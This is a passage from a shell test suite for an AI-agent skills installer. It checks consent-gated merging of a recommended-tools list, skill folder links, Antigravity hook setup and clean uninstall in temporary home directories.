json.dump(d, open(p, "w", encoding="utf-8"))
EOF
  su
  [ "$(rj "[i['id'] for i in d['items'] if i.get('id') in ('ponytail','superpowers','headroom')]")" = "['superpowers']" ] \
    && [ "$(rj "'ponytail' in d['dismissed'] and 'headroom' in d['dismissed']")" = True ] \
    && pass "R3 removed and dismissed items stay gone; an item the list never saw is added" || bad "R3 wrong merge: $(rj "[i.get('id') for i in d['items']]") dismissed=$(rj "d['dismissed']")"
  # R3b: an item the kit offered and has since retired goes; one of the user's own with an id of its own stays.
  $PY - "$G/.the-agent-kit/recommended.json" <<'EOF'
import json, sys
p = sys.argv[1]; d = json.load(open(p, encoding="utf-8"))
d["items"] += [{"id": "old-thing", "name": "retired", "when": "always", "claude": {"mcp": "x", "install": "y"}},
               {"id": "mine-1", "name": "kept", "when": "always", "claude": {"mcp": "z", "install": "y"}}]
d["seeded"].append("old-thing")
json.dump(d, open(p, "w", encoding="utf-8"))
EOF
  su
  [ "$(rj "[i['id'] for i in d['items'] if i.get('id') in ('old-thing','mine-1')]")" = "['mine-1']" ] && has 'retired' "$o" \
    && ls "$g/.the-agent-kit/"recommended.json.bak-agent-kit-* >/dev/null 2>&1 \
    && pass "R3b a retired kit item is dropped, the user's own id kept, a backup left, and the run says what changed" || bad "R3b retired item handling wrong: $o"
  # R4: a list that cannot be parsed is left exactly as it is, and the run says so.
  printf '{ not json' > "$RL"
  su
  [ "$(cat "$RL")" = '{ not json' ] && has 'recommended.json' "$o" \
    && pass "R4 an unreadable list is left untouched and named" || bad "R4 unreadable list handled wrongly: $o"
  # R5: no list yet -> seeded from the kit, with the record the next merge needs.
  rm -f "$RL"; su
  [ "$(rj "len(d['items'])")" = 10 ] &&[ "$(rj "sorted(d['seeded']) == sorted(i['id'] for i in d['items'])")" = True ] \
    && [ "$(rj "d['dismissed']")" = "[]" ] \
    && pass "R5 a fresh machine is seeded with every item and the record of them" || bad "R5 fresh seed wrong: $(cat "$RL" 2>/dev/null | head -c 200)"
  # R5b: the kit's list may have just come off the network (update), and its text lands in the agent's
  # context, so without a yes the merge is only described: the user's list stays byte-identical.
  cat > "$RL" <<'EOF'
{"items":[{"name":"Context7 MCP (library docs)","when":"always","claude":{"mcp":"context7","install":"old command"}}]}
EOF
  cp "$RL" "$g/before.json"
  src=0; o=$(HOME="$g" USERPROFILE="$G" AGENT_KIT_APPLY= AGENT_KIT_LIB=1 sh -c '. "$0"; setup_machine' "$KIT/install.sh" </dev/null 2>&1) || src=$?
  cmp -s "$RL" "$g/before.json" && has 'recommended tools:.*update Context7' "$o" && has 'AGENT_KIT_APPLY' "$o" \
    && pass "R5b without consent the merge is listed, not applied: the list is byte-identical" || bad "R5b the list changed (or the change was not listed) without consent: $o"
  # R6: a kit list with no usable items (a bad download) retires nothing from the user's list.
  printf '{"items":[]}' > "$g/empty.json"; cp "$RL" "$g/before.json"
  HOME="$g" USERPROFILE="$G" AGENT_KIT_LIB=1 sh -c '. "$0"; merge_recommended "$1" "$2"' "$KIT/install.sh" "$(wq "$g/empty.json")" "$(wq "$RL")" >/dev/null 2>&1
  cmp -s "$RL" "$g/before.json" && pass "R6 an empty kit list changes nothing in the user's list" || bad "R6 an empty kit list altered the user's list"
  # R7: a list whose seeded or dismissed is not a list is treated as unreadable, not crashed on.
  printf '{"items":[],"seeded":"x"}' > "$RL"; cp "$RL" "$g/before.json"; su
  cmp -s "$RL" "$g/before.json" && has 'recommended.json' "$o" && pass "R7 a malformed seeded field is left untouched and named" || bad "R7 malformed list handled wrongly: $o"
  rm -rf "$g"
else
  bad "no python - the recommended list refresh NOT tested"
fi

# ---------- machine-wide skills: one real copy, linked into the other tools ----------
# The kit's skills are installed once per machine: a real copy in ~/.agents/skills (Codex reads it),
# one directory link per skill in ~/.claude/skills (a junction on Windows, which needs no admin; a symlink
# elsewhere), and a skills.json entry for Antigravity. The installer creates and removes only what it
# owns: a folder of the user's with the same name is left alone and reported. Everything runs in a temp HOME.
echo "== machine-wide skills =="
if [ -n "$PY" ]; then
  wq() { cygpath -m "$1" 2>/dev/null || printf '%s' "$1"; }
  SK=$(ls "$KIT/claude/skills" | tr '\n' ' ')
  nsk=$(ls "$KIT/claude/skills" | wc -l | tr -d ' ')
  home_() { g=$(mktemp -d) || exit 2; G=$(wq "$g"); mkdir -p "$g/.claude" "$g/.gemini/config"; }
  su() {  # $1 = AGENT_KIT_APPLY ("" = no consent), $2 = link kind override ("" = platform default)
    src=0; o=$(env HOME="$g" USERPROFILE="$G" AGENT_KIT_APPLY="$1" AGENT_KIT_LINK_KIND="${2:-}" AGENT_KIT_LIB=1 sh -c '. "$0"; setup_machine' "$KIT/install.sh" </dev/null 2>&1) || src=$?; }
  # Uninstall changes the user's settings too now, so it takes the same consent as install.
  undo_() { src=0; o=$(env HOME="$g" USERPROFILE="$G" AGENT_KIT_APPLY=1 sh "$KIT/install.sh" uninstall </dev/null 2>&1) || src=$?; }
  lnk() {  # $1 = path -> "link ok" when it is a symlink or junction resolving to the same-named folder in ~/.agents/skills
    $PY - "$(wq "$1")" <<'EOF'
import os, sys
p = sys.argv[1]
st = os.lstat(p)
j = bool(getattr(st, "st_file_attributes", 0) & 0x400)
rp = os.path.realpath(p).replace("\\", "/").lower()
print("link" if (os.path.islink(p) or j) else "plain", "ok" if rp.endswith("/.agents/skills/" + os.path.basename(p).lower()) else "elsewhere")
EOF
  }
  sj_() { $PY -c "import json,sys; d=json.load(open(sys.argv[1],encoding='utf-8')); print($2)" "$(wq "$1")" 2>/dev/null; }
  # W1-W3: a fresh machine with all three tools: copy, links, skills.json; a second run changes nothing.
  home_
  su ""
  [ ! -e "$g/.agents" ] && [ ! -e "$g/.gemini/config/skills.json" ] && has 'AGENT_KIT_APPLY' "$o" \
    && pass "W0 no consent: no skill copy, link or skills.json is written" || bad "W0 wrote skills without consent: $o"
  su 1
  m=""; for n in $SK; do [ -f "$g/.agents/skills/$n/SKILL.md" ] && [ "$(lnk "$g/.agents/skills/$n")" = "plain ok" ] || m="$m $n"; done
  [ -z "$m" ] && pass "W1 ~/.agents/skills holds one real copy of each of the $nsk kit skills (Codex reads it)" || bad "W1 canonical copies missing or linked:$m: $o"
  m=""; for n in $SK; do [ "$(lnk "$g/.claude/skills/$n")" = "link ok" ] && [ -f "$g/.claude/skills/$n/SKILL.md" ] || m="$m $n"; done
  [ -z "$m" ] && pass "W2 ~/.claude/skills/<name> is a directory link to the one copy, and the skill reads through it" || bad "W2 links wrong:$m: $o"
  [ "$(sj_ "$g/.gemini/config/skills.json" "d['entries'][0]['path']")" = '~/.agents/skills' ] \
    && [ "$(sj_ "$g/.gemini/config/skills.json" "sorted(d['entries'][0]['include_only']) == sorted('$SK'.split())")" = True ] \
    && pass "W3 skills.json points Antigravity at ~/.agents/skills, limited to the kit's skills" || bad "W3 skills.json wrong: $(cat "$g/.gemini/config/skills.json" 2>/dev/null)"
  cp "$g/.gemini/config/skills.json" "$g/sj.before"; before=$(ls -R "$g/.agents" "$g/.claude" "$g/.gemini" | md5sum); su 1
  [ "$(ls -R "$g/.agents" "$g/.claude" "$g/.gemini" | md5sum)" = "$before" ] && cmp -s "$g/.gemini/config/skills.json" "$g/sj.before" \
    && pass "W4 a second install changes nothing (no new file, backup or rewrite)" || bad "W4 re-run not idempotent: $o"
  # W5: the canonical copy is kit-owned: a drifted file is restored, and a link keeps working through it.
  printf 'drifted\n' > "$g/.agents/skills/tidy/SKILL.md"; su 1
  cmp -s "$g/.agents/skills/tidy/SKILL.md" "$KIT/claude/skills/tidy/SKILL.md" && [ "$(lnk "$g/.claude/skills/tidy")" = "link ok" ] \
    && pass "W5 a drifted kit copy is refreshed and its link still resolves" || bad "W5 drifted copy not refreshed: $o"
  # W5b: a skill the kit installed (it is in the install record) and a later kit no longer ships goes on
  # install: its copy, its ~/.claude/skills link and its skills.json name. A skill of the user's (no kit
  # mark) stays, and so does a copy the user made of a kit skill: it carries the mark but is not in the
  # record, and the record, not the mark, says what the kit installed.
  cp -r "$g/.agents/skills/tidy" "$g/.agents/skills/old-kit-skill"; cp -r "$g/.agents/skills/tidy" "$g/.agents/skills/my-renamed"
  printf "This folder is a copy made by the-agent-kit's install.sh; install refreshes it and uninstall removes it.\nskill: old-kit-skill\n" > "$g/.agents/skills/old-kit-skill/.the-agent-kit"
  mkdir -p "$g/.agents/skills/mine-unmarked"; printf 'x\n' > "$g/.agents/skills/mine-unmarked/SKILL.md"
  $PY - "$(wq "$g")" <<'EOF'
import json, os, subprocess, sys
g = sys.argv[1]; dst = os.path.join(g, ".agents", "skills", "old-kit-skill"); link = os.path.join(g, ".claude", "skills", "old-kit-skill")
if os.name == "nt":
    subprocess.run(["cmd", "/c", "mklink", "/J", os.path.normpath(link), os.path.normpath(dst)], capture_output=True, check=True)
else:
    os.symlink(dst, link, target_is_directory=True)
p = os.path.join(g, ".gemini", "config", "skills.json"); d = json.load(open(p, encoding="utf-8"))
d["entries"][0]["include_only"].append("old-kit-skill"); json.dump(d, open(p, "w", encoding="utf-8"))
r = os.path.join(g, ".the-agent-kit", ".install-record.json"); rec = json.load(open(r, encoding="utf-8"))
rec["entries"] += [{"kind": "dir", "path": dst, "name": "old-kit-skill", "value": "x"},
                   {"kind": "link", "path": link, "value": dst},
                   {"kind": "listitem", "file": p, "value": "old-kit-skill"}]
json.dump(rec, open(r, "w", encoding="utf-8"))
EOF
  su 1
  [ ! -e "$g/.agents/skills/old-kit-skill" ] && ! [ -e "$g/.claude/skills/old-kit-skill" ] && ! [ -L "$g/.claude/skills/old-kit-skill" ] \
    && [ -f "$g/.agents/skills/mine-unmarked/SKILL.md" ] && [ -f "$g/.agents/skills/my-renamed/SKILL.md" ] \
    && [ -f "$g/.agents/skills/tidy/SKILL.md" ] && [ "$(lnk "$g/.claude/skills/tidy")" = "link ok" ] \
    && [ "$(sj_ "$g/.gemini/config/skills.json" "'old-kit-skill' in d['entries'][0]['include_only']")" = False ] \
    && pass "W5b a kit skill the kit no longer ships is removed with its link and skills.json name; the user's own and a renamed copy stay" \
    || bad "W5b retired kit skill kept or user skill touched: $o"
  rm -rf "$g/.agents/skills/mine-unmarked" "$g/.agents/skills/my-renamed"
  # W6: undo removes what the installer made and nothing else.
  mkdir -p "$g/.agents/skills/mine" "$g/.claude/skills/theirs"; printf 'x\n' > "$g/.agents/skills/mine/SKILL.md"; printf 'y\n' > "$g/.claude/skills/theirs/SKILL.md"
  $PY - "$(wq "$g/.gemini/config/skills.json")" <<'EOF'
import json, sys
p = sys.argv[1]; d = json.load(open(p, encoding="utf-8")); d["entries"].insert(0, {"path": "~/my-skills"})
json.dump(d, open(p, "w", encoding="utf-8"))
EOF
  undo_
  m=""; for n in $SK; do [ -e "$g/.claude/skills/$n" ] || [ -L "$g/.claude/skills/$n" ] || [ -e "$g/.agents/skills/$n" ] && m="$m $n"; done
  [ -z "$m" ] && [ -f "$g/.agents/skills/mine/SKILL.md" ] && [ -f "$g/.claude/skills/theirs/SKILL.md" ] \
    && [ "$(sj_ "$g/.gemini/config/skills.json" "[e['path'] for e in d['entries']]")" = "['~/my-skills']" ] \
    && pass "W6 uninstall removes the kit's links, copies and skills.json entry, and leaves the user's own skills and entries" || bad "W6 undo wrong (left:$m): $o"
  rm -rf "$g"
  # W7-W9: what the installer does not own it does not touch, and it says so.
  home_
  mkdir -p "$g/.claude/skills/tidy" "$g/.agents/skills/writing-docs" "$g/elsewhere"
  printf 'mine\n' > "$g/.claude/skills/tidy/SKILL.md"; printf 'mine\n' > "$g/.agents/skills/writing-docs/SKILL.md"
  $PY - "$(wq "$g")" <<'EOF'
import os, subprocess, sys
g = sys.argv[1]
target = os.path.join(g, "elsewhere"); link = os.path.join(g, ".claude", "skills", "orchestrating-work")
if os.name == "nt":
    subprocess.run(["cmd", "/c", "mklink", "/J", os.path.normpath(link), os.path.normpath(target)], check=True, capture_output=True)
else:
    os.symlink(target, link)
EOF
  su 1
  [ "$(cat "$g/.claude/skills/tidy/SKILL.md")" = mine ] && [ "$(lnk "$g/.claude/skills/tidy")" = "plain elsewhere" ] && has 'tidy' "$(printf '%s' "$o" | grep -i 'WARN\|!')" \
    && pass "W7 a folder of the user's with a kit skill's name is left alone, with a warning" || bad "W7 user folder touched or not reported: $o"
  [ "$(cat "$g/.agents/skills/writing-docs/SKILL.md")" = mine ] && [ ! -e "$g/.claude/skills/writing-docs" ] \
    && pass "W8 a ~/.agents/skills folder that is not the kit's is left alone, and no link points at it" || bad "W8 foreign canonical folder touched or linked: $o"
  [ "$(lnk "$g/.claude/skills/orchestrating-work")" = "link elsewhere" ] \
    && pass "W9 a link of the user's pointing elsewhere is left alone" || bad "W9 foreign link replaced: $(lnk "$g/.claude/skills/orchestrating-work")"
  undo_
  [ -d "$g/elsewhere" ] && [ "$(lnk "$g/.claude/skills/orchestrating-work")" = "link elsewhere" ] && [ "$(cat "$g/.claude/skills/tidy/SKILL.md")" = mine ] \
    && [ "$(cat "$g/.agents/skills/writing-docs/SKILL.md")" = mine ] \
    && pass "W9b uninstall leaves a foreign link, a foreign folder and the foreign target untouched" || bad "W9b undo removed something it does not own: $o"
  rm -rf "$g"
  # W10: an existing skills.json keeps every entry; the kit's entry is added, or extended when the user
  # already has one for ~/.agents/skills; one that exposes the whole folder already covers the kit.
  home_
  printf '{"entries":[{"path":"~/mine"},{"path":"~/.agents/skills","include_only":["other"]}],"inherits":[{"path":"/x/skills.json"}]}\n' > "$g/.gemini/config/skills.json"
  su 1
  [ "$(sj_ "$g/.gemini/config/skills.json" "d['entries'][0]['path'], sorted(d['entries'][1]['include_only']) == sorted('other $SK'.split()), len(d['entries']), d['inherits'][0]['path']")" = "~/mine True 2 /x/skills.json" ] \
    && ls "$g/.gemini/config/"skills.json.bak-agent-kit-* >/dev/null 2>&1 \
    && pass "W10 an existing skills.json keeps its entries and inherits; the user's own entry is extended; a backup is left" || bad "W10 skills.json merge wrong: $(cat "$g/.gemini/config/skills.json")"
  printf '{"entries":[{"path":"~/.agents/skills"}]}\n' > "$g/.gemini/config/skills.json"; cp "$g/.gemini/config/skills.json" "$g/sj.before"; su 1
  cmp -s "$g/.gemini/config/skills.json" "$g/sj.before" && pass "W10b an entry that already exposes all of ~/.agents/skills is left as it is" || bad "W10b whole-folder entry rewritten"
  printf '{ not json' > "$g/.gemini/config/skills.json"; su 1
  [ "$(cat "$g/.gemini/config/skills.json")" = '{ not json' ] && has 'skills.json' "$(printf '%s' "$o" | grep -i 'WARN\|!')" \
    && pass "W10c an unreadable skills.json is left untouched and named" || bad "W10c unreadable skills.json handled wrongly: $o"
  rm -rf "$g"
  # W10d: a symlinked skills.json is not replaced by a plain file; an entry with keys of its own is not undone.
  home_; vic=$(mktemp -d); printf '{"entries":[{"path":"~/theirs"}]}\n' > "$vic/real.json"
  if MSYS=winsymlinks:nativestrict ln -s "$vic/real.json" "$g/.gemini/config/skills.json" 2>/dev/null && [ -L "$g/.gemini/config/skills.json" ]; then
    su 1
    [ -L "$g/.gemini/config/skills.json" ] && [ "$(cat "$vic/real.json")" = '{"entries":[{"path":"~/theirs"}]}' ] && has 'symlink' "$(printf '%s' "$o" | grep '!')" \
      && pass "W10d a symlinked skills.json is left a symlink, unchanged, and named" || bad "W10d symlinked skills.json replaced or written through: $o"
  else pass "W10d (this platform cannot create symlinks; skipped)"; fi
  rm -rf "$g" "$vic"
  home_
  printf '{"entries":[{"path":"~/.agents/skills","include_only":["generating-reports","orchestrating-work","dispatch","tidy","writing-docs"],"exclude":["x-.*"]}]}\n' > "$g/.gemini/config/skills.json"
  cp "$g/.gemini/config/skills.json" "$g/sj.before"; su 1; undo_
  cmp -s "$g/.gemini/config/skills.json" "$g/sj.before" && has 'skills.json' "$(printf '%s' "$o" | grep '!')" \
    && pass "W10e uninstall keeps a skills.json entry that carries keys of the user's own, and says so" || bad "W10e undo rewrote an entry with other keys: $(cat "$g/.gemini/config/skills.json")"
  rm -rf "$g"
  # W10f: a skills.json entry naming a skill whose folder is the USER'S (no kit marker) is theirs: uninstall keeps both.
  home_
  mkdir -p "$g/.agents/skills/tidy"; printf 'mine\n' > "$g/.agents/skills/tidy/SKILL.md"
  printf '{"entries":[{"path":"~/.agents/skills","include_only":["tidy"]}]}\n' > "$g/.gemini/config/skills.json"
  cp "$g/.gemini/config/skills.json" "$g/sj.before"; undo_
  cmp -s "$g/.gemini/config/skills.json" "$g/sj.before" && [ "$(cat "$g/.agents/skills/tidy/SKILL.md")" = mine ] \
    && pass "W10f uninstall leaves a user-owned skill and the skills.json entry that lists it" || bad "W10f undo removed a user-owned skill's entry: $(cat "$g/.gemini/config/skills.json")"
  rm -rf "$g"
  # W10g: a leftover ~/.agents/skills/<n>.agent-kit-new the kit cannot vouch for is never deleted: that skill is skipped, with a warning.
  home_
  mkdir -p "$g/.agents/skills/tidy.agent-kit-new"; printf 'precious\n' > "$g/.agents/skills/tidy.agent-kit-new/notes.txt"
  su 1
  [ "$(cat "$g/.agents/skills/tidy.agent-kit-new/notes.txt")" = precious ] && [ ! -e "$g/.agents/skills/tidy" ] \
    && [ -f "$g/.agents/skills/writing-docs/SKILL.md" ] && has 'agent-kit-new' "$(printf '%s' "$o" | grep -i 'WARN\|!')" \
    && pass "W10g an existing <skill>.agent-kit-new is left alone and named; that skill is skipped, the others still install" || bad "W10g temp-folder name reused or not reported: $o"
  rm -rf "$g"
  # W11: a tool that is not installed is not set up: no ~/.claude or ~/.gemini is created for it, while
  # the one real copy still lands where Codex reads it.
  g=$(mktemp -d) || exit 2; G=$(wq "$g")
  su 1
  [ -f "$g/.agents/skills/tidy/SKILL.md" ] && [ ! -e "$g/.claude" ] && [ ! -e "$g/.gemini" ] \
    && pass "W11 without Claude Code or Antigravity on the machine, only the ~/.agents/skills copy is made" || bad "W11 created folders for absent tools: $(ls -A "$g")"
  rm -rf "$g"
  # W12: the symlink path (POSIX default; forced here so Windows exercises it too when it may make symlinks).
  home_
  su 1 symlink
  if [ "$(lnk "$g/.claude/skills/tidy")" = "link ok" ]; then
    $PY -c "import os,sys; sys.exit(0 if os.path.islink(sys.argv[1]) else 1)" "$(wq "$g/.claude/skills/tidy")" \
      && pass "W12 the symlink path makes real symlinks that resolve to the one copy" || bad "W12 AGENT_KIT_LINK_KIND=symlink did not make a symlink"
    undo_
    [ ! -e "$g/.claude/skills/tidy" ] && [ ! -L "$g/.claude/skills/tidy" ] && [ ! -e "$g/.agents/skills/tidy" ] \
      && pass "W12b uninstall removes symlinks it made" || bad "W12b symlink not removed: $o"
  else
    case "$o" in *WARN*|*'!'*) pass "W12 (this platform may not create symlinks; the failure was reported, not hidden)" ;; *) bad "W12 symlink creation failed silently: $o" ;; esac
  fi
  rm -rf "$g"
  # W13: the doctor says when the kit is not installed on this machine (here: a share from before the
  # install record), and is quiet once setup has run.
  home_
  mkdir -p "$g/.the-agent-kit"; cp -r "$KIT/claude/skills" "$g/.the-agent-kit/skills"
  d=$(cd "$g" && HOME="$g" USERPROFILE="$G" sh "$KIT/install.sh" check 2>&1)
  has 'predates the install record.*install.sh update' "$d" && pass "W13 check notes the machine-wide install is missing or old" || bad "W13 check silent about a missing machine-wide install: $(printf '%s' "$d" | grep -i -E 'entries|record')"
  su 1; d=$(cd "$g" && HOME="$g" USERPROFILE="$G" sh "$KIT/install.sh" check 2>&1)
  has "machine-wide entries: installed and current" "$d" && pass "W13 check is quiet once they are in place" || bad "W13 check still notes it after setup: $(printf '%s' "$d" | grep -i -E 'entries|record')"
  rm -rf "$g"
else
  bad "no python - machine-wide skills NOT tested"
fi

# ---------- Antigravity session-start check: a global SessionStart hook ----------
# Antigravity's built-in docs (agy-customizations/docs/hooks.md, agy 1.5.1) define a SessionStart hook that
# runs once when a conversation starts, answered with {"injectSteps":[{"ephemeralMessage":"..."}]}, in a
# hooks.json in the global customization root ~/.gemini/config. Older kits used PreInvocation, which fires
# before every model call. install merges one named hook into that file, which other tools also write to:
# every existing entry is kept, the write is atomic, and a second run changes nothing. The hook calls a
# launcher beside hooks.json by bare name, because a quoted path with a space breaks a hook.
echo "== Antigravity session-start check =="
if [ -n "$PY" ]; then
  wq() { cygpath -m "$1" 2>/dev/null || printf '%s' "$1"; }
  home_() { g=$(mktemp -d) || exit 2; G=$(wq "$g"); mkdir -p "$g/.gemini/config"; }
  su() { src=0; o=$(env HOME="$g" USERPROFILE="$G" AGENT_KIT_APPLY="$1" AGENT_KIT_LIB=1 sh -c '. "$0"; setup_machine' "$KIT/install.sh" </dev/null 2>&1) || src=$?; }
  hk() { $PY -c "import json,sys; d=json.load(open(sys.argv[1],encoding='utf-8')); print($2)" "$(wq "$1")" 2>/dev/null; }
  HJ() { printf '%s' "$g/.gemini/config/hooks.json"; }
  orca='{"orca-status":{"PreInvocation":[{"type":"command","command":"C:/x/orca.exe -a b","timeout":10}],"Stop":[{"type":"command","command":"echo bye"}],"PreToolUse":[{"matcher":"*","hooks":[{"type":"command","command":"orca pre"}]}]}}'
  home_
  printf '%s\n' "$orca" > "$(HJ)"; cp "$(HJ)" "$g/orca.json"
  su ""
  cmp -s "$(HJ)" "$g/orca.json" && [ ! -e "$g/.gemini/config/agent-kit-check.py" ] \
    && pass "G0 no consent: hooks.json and the config folder are untouched" || bad "G0 wrote Antigravity files without consent: $o"
  su 1
  $PY - "$(wq "$(HJ)")" "$(wq "$g/orca.json")" <<'EOF' && pass "G1 the check is one named SessionStart hook; every entry that was there is kept exactly" || bad "G1 hooks.json wrong: $(cat "$(HJ)")"
import json, re, sys
d, o = json.load(open(sys.argv[1], encoding="utf-8")), json.load(open(sys.argv[2], encoding="utf-8"))
assert d["orca-status"] == o["orca-status"], "existing hook changed"
mine = d["the-agent-kit-check"]
assert list(mine) == ["SessionStart"], list(mine)
h = mine["SessionStart"][0]
assert re.fullmatch(r"(python3?|py -3) agent-kit-check\.py --tool antigravity", h["command"]), h
assert h["type"] == "command" and h["timeout"] == 10 and '"' not in h["command"]
EOF
  [ -f "$g/.gemini/config/agent-kit-check.py" ] && ls "$g/.gemini/config/"hooks.json.bak-agent-kit-* >/dev/null 2>&1 \
    && ! ls -a "$g/.gemini/config" | grep -q '\.tmp$' \
    && cmp -s "$(ls "$g/.gemini/config/"hooks.json.bak-agent-kit-* | head -1)" "$g/orca.json" \
    && pass "G2 the launcher is written, the original is backed up byte for byte, no temp file is left" || bad "G2 launcher/backup/temp wrong: $(ls -a "$g/.gemini/config")"
  # The skills entry and the hook are written by the same run into two different files: neither may carry the other's data.
  [ "$(hk "$g/.gemini/config/skills.json" "d['entries'][0]['path'], 'the-agent-kit-check' in d")" = "~/.agents/skills False" ] \
    && [ "$(hk "$(HJ)" "'entries' in d")" = False ] \
    && pass "G2b skills.json and hooks.json each hold their own data when one run writes both" || bad "G2b files crossed: $(cat "$g/.gemini/config/skills.json")"
  before=$(ls -a "$g/.gemini/config" | md5sum); cp "$(HJ)" "$g/h.before"; su 1
  [ "$(ls -a "$g/.gemini/config" | md5sum)" = "$before" ] && cmp -s "$(HJ)" "$g/h.before" \
    && pass "G3 a second install changes nothing" || bad "G3 re-run not idempotent: $o"
  # G4: the launcher answers in Antigravity's contract from the folder hooks.json is in, and says {} without a kit.
  ah=$(mktemp -d); AH=$(wq "$ah"); mkdir -p "$ah/.the-agent-kit/hooks"; cp "$KIT/hooks/kit-check.py" "$ah/.the-agent-kit/hooks/"; printf 'abc1234\n' > "$ah/.the-agent-kit/.kit-version"
  git init -q -b main "$ah/src" && ( cd "$ah/src" && git -c user.email=t@e.com -c user.name=T commit -q --allow-empty -m r1 )
  o=$(cd "$g/.gemini/config" && printf '{"conversationId":"c1","workspacePaths":["%s"]}' "$AH" | HOME="$ah" USERPROFILE="$AH" AGENT_KIT_REPO="$(wq "$ah/src")" $PY agent-kit-check.py --tool antigravity 2>/dev/null)
  has 'install.sh update' "$o" && has 'ephemeralMessage' "$o" \
    && pass "G4 the launcher runs the installed check and injects its note" || bad "G4 the launcher did not reach the check: $o"
  rm -rf "$ah/.the-agent-kit"; mkdir -p "$ah/.the-agent-kit"
  o=$(cd "$g/.gemini/config" && printf '{"conversationId":"c2"}' | HOME="$ah" USERPROFILE="$AH" $PY agent-kit-check.py --tool antigravity 2>/dev/null)
  [ "$o" = '{}' ] && pass "G4b without the installed check the launcher answers {} (a hook must always answer JSON)" || bad "G4b launcher without a kit: [$o]"
  rm -rf "$ah"
  # G5: a stale launcher and a stale kit entry are refreshed; a different entry under the same name is not ours.
  printf '# The Agent Kit: launcher for the session-start check (old)\nstale\n' > "$g/.gemini/config/agent-kit-check.py"
  # Stale = an older spelling of the kit's own command (another interpreter): the whole entry is the kit's.
  $PY - "$(wq "$(HJ)")" <<'EOF'
import json, sys
p = sys.argv[1]; d = json.load(open(p, encoding="utf-8")); h = d["the-agent-kit-check"]["SessionStart"][0]
h["command"] = ("python3 " if h["command"].startswith("py -3 ") else "py -3 ") + "agent-kit-check.py --tool antigravity"
h["timeout"] = 99
json.dump(d, open(p, "w", encoding="utf-8"))
EOF
  su 1
  ! grep -q '^stale$' "$g/.gemini/config/agent-kit-check.py" && [ "$(hk "$(HJ)" "d['the-agent-kit-check']['SessionStart'][0]['timeout']")" = 10 ] && [ "$(hk "$(HJ)" "sorted(d)")" = "['orca-status', 'the-agent-kit-check', 'the-agent-kit-progress']" ] \
    && pass "G5 a stale launcher and a stale kit entry are brought current" || bad "G5 stale files not refreshed: $o"
  # G5b: the kit's current command with a value the user set (a longer timeout): the user's, kept.
  $PY - "$(wq "$(HJ)")" <<'EOF'
import json, sys
p = sys.argv[1]; d = json.load(open(p, encoding="utf-8")); d["the-agent-kit-check"]["SessionStart"][0]["timeout"] = 99
json.dump(d, open(p, "w", encoding="utf-8"))
EOF
  su 1
  [ "$(hk "$(HJ)" "d['the-agent-kit-check']['SessionStart'][0]['timeout']")" = 99 ] \
    && pass "G5b a value the user set on the kit's own entry is kept" || bad "G5b user's timeout overwritten: $o"
  # G5c: an older kit's PreInvocation entry, with the current command, is the kit's: moved to SessionStart.
  $PY - "$(wq "$(HJ)")" <<'EOF'
import json, sys
p = sys.argv[1]; d = json.load(open(p, encoding="utf-8")); v = d["the-agent-kit-check"]
d["the-agent-kit-check"] = {"PreInvocation": [dict(v["SessionStart"][0], timeout=10)]}
json.dump(d, open(p, "w", encoding="utf-8"))
EOF
  su 1
  [ "$(hk "$(HJ)" "sorted(d['the-agent-kit-check'])")" = "['SessionStart']" ] && [ "$(hk "$(HJ)" "sorted(d)")" = "['orca-status', 'the-agent-kit-check', 'the-agent-kit-progress']" ] \
    && pass "G5c an older kit's PreInvocation entry is moved to SessionStart" || bad "G5c the PreInvocation entry was not migrated: $(cat "$(HJ)")"
  # G5d: a timeout the user set on that old entry moves with it, and a later run keeps it.
  $PY - "$(wq "$(HJ)")" <<'EOF'
import json, sys
p = sys.argv[1]; d = json.load(open(p, encoding="utf-8")); v = d["the-agent-kit-check"]
d["the-agent-kit-check"] = {"PreInvocation": [dict(v["SessionStart"][0], timeout=30)]}
json.dump(d, open(p, "w", encoding="utf-8"))
EOF
  su 1; t1=$(hk "$(HJ)" "d['the-agent-kit-check']['SessionStart'][0]['timeout']"); su 1
  [ "$t1" = 30 ] && [ "$(hk "$(HJ)" "d['the-agent-kit-check']['SessionStart'][0]['timeout']")" = 30 ] \
    && pass "G5d a timeout set on the old entry moves to SessionStart and stays" || bad "G5d the user's timeout was lost in the move (got $t1): $(cat "$(HJ)")"
  $PY - "$(wq "$(HJ)")" <<'EOF'
import json, sys
p = sys.argv[1]; d = json.load(open(p, encoding="utf-8")); d["the-agent-kit-check"]["SessionStart"][0]["timeout"] = 10
json.dump(d, open(p, "w", encoding="utf-8"))
EOF
  $PY - "$(wq "$(HJ)")" <<'EOF'
import json, sys
p = sys.argv[1]; d = json.load(open(p, encoding="utf-8")); d["the-agent-kit-check"] = {"PreInvocation": [{"command": "echo mine"}]}
json.dump(d, open(p, "w", encoding="utf-8"))
EOF
  cp "$(HJ)" "$g/h.before"; su 1
  cmp -s "$(HJ)" "$g/h.before" && has 'the-agent-kit' "$(printf '%s' "$o" | grep '!')" \
    && pass "G6 an entry named the-agent-kit that is not the kit's is left alone, with a warning" || bad "G6 foreign entry replaced or not reported: $o"
  # G7: undo takes the kit's hook and launcher and nothing else.
  printf '%s\n' "$orca" > "$(HJ)"; su 1
  src=0; o=$(env HOME="$g" USERPROFILE="$G" AGENT_KIT_APPLY=1 sh "$KIT/install.sh" uninstall </dev/null 2>&1) || src=$?
  [ "$(hk "$(HJ)" "sorted(d)")" = "['orca-status']" ] && [ ! -e "$g/.gemini/config/agent-kit-check.py" ] \
    && pass "G7 uninstall removes the kit's hook and launcher and keeps the other tool's hooks" || bad "G7 undo wrong: $(cat "$(HJ)")"
  # G7b: undo also removes an older kit's PreInvocation entry.
  printf '%s\n' "$orca" > "$(HJ)"; su 1
  $PY - "$(wq "$(HJ)")" <<'EOF'
import json, sys
p = sys.argv[1]; d = json.load(open(p, encoding="utf-8")); v = d["the-agent-kit-check"]
d["the-agent-kit-check"] = {"PreInvocation": v["SessionStart"]}
json.dump(d, open(p, "w", encoding="utf-8"))
EOF
  src=0; o=$(env HOME="$g" USERPROFILE="$G" AGENT_KIT_APPLY=1 sh "$KIT/install.sh" uninstall </dev/null 2>&1) || src=$?
  [ "$(hk "$(HJ)" "sorted(d)")" = "['orca-status']" ] \
    && pass "G7b uninstall removes an older kit's PreInvocation entry too" || bad "G7b undo left the old entry: $(cat "$(HJ)")"
  rm -rf "$g"
  # G8: a hooks.json that is not a JSON object, or is a symlink, is never rewritten or written through.
  home_; printf '{ not json' > "$(HJ)"; su 1
  [ "$(cat "$(HJ)")" = '{ not json' ] && has 'hooks.json' "$(printf '%s' "$o" | grep '!')" \
